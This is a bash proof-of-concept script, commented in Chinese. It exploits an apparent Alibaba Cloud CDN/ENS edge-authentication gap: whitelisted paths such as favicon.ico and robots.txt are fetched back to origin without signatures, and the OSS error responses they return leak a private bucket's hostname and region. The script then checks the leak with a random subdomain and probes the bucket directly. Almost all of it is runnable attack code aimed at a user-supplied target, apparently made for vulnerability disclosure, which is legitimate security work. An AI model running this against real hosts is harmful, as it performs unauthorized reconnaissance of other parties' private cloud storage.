#!/usr/bin/env bash
# 阿里云 ENS/CDN 鉴权白名单免签名回源 → 私有 OSS 桶名/区域泄露
# 用法: CDN_HOST=<hash>.<cdn-suffix> bash cdn_oss_bucket_leak.sh
set -u
CDN_HOST="${CDN_HOST:?set CDN_HOST, e.g. abc123.cdn.example.com}"
CURL="curl -sk --noproxy * -D - --max-time 15"

echo "=== [0] 基线：确认识别边缘鉴权（应为 403 denied by req auth: no url arg auth_key）"
$CURL "https://$CDN_HOST/index.html" -o /dev/null | sed -n '1p;/Tengine/p'

echo "=== [1] 白名单路径免签名回源（关键两发，?x=$RANDOM 避缓存）"
for p in favicon.ico crossdomain.xml robots.txt apple-touch-icon.png; do
  echo "--- /$p"
  $CURL "https://$CDN_HOST/$p?x=$RANDOM" -o "/tmp/$p.body" | sed -n '1p;/X-Oss/p'
  grep -o '<HostId>[^<]*</HostId>\|<Code>[^<]*</Code>' "/tmp/$p.body" 2>/dev/null
done

echo "=== [2] 全域性复核（随机前缀，HostId 必须与上面一致）"
HOSTID=$(grep -ho '[a-z0-9-]*\.oss-[a-z0-9-]*\.aliyuncs\.com' /tmp/*.body 2>/dev/null | head -1)
echo "leaked hostid: ${HOSTID:-<none>}"
if [ -n "$HOSTID" ]; then
  RAND="zzq$RANDOM"
  SUB="${RAND}.${CDN_HOST#*.}"
  echo "--- random prefix: $SUB"
  $CURL "https://$SUB/favicon.ico?x=$RANDOM" -o /tmp/r.body | sed -n '1p;/X-Oss/p'
  grep -o '<HostId>[^<]*</HostId>' /tmp/r.body 2>/dev/null

  echo "=== [3] 桶私有性确认（直连 bucket）"
  curl -sk --noproxy '*' --max-time 15 -o /dev/null -w 'list: %{http_code}\n' "https://$HOSTID/"
  curl -sk --noproxy '*' --max-time 15 "https://$HOSTID/probe-$RANDOM" \
    | grep -o '<Code>[^<]*</Code>\|<Message>[^<]*</Message>'
  # 期望: list -> 403 AccessDenied / Anonymous user has no right to access this bucket
  #       对象  -> 400 PublicEndpointForbidden / please use CNAME instead
fi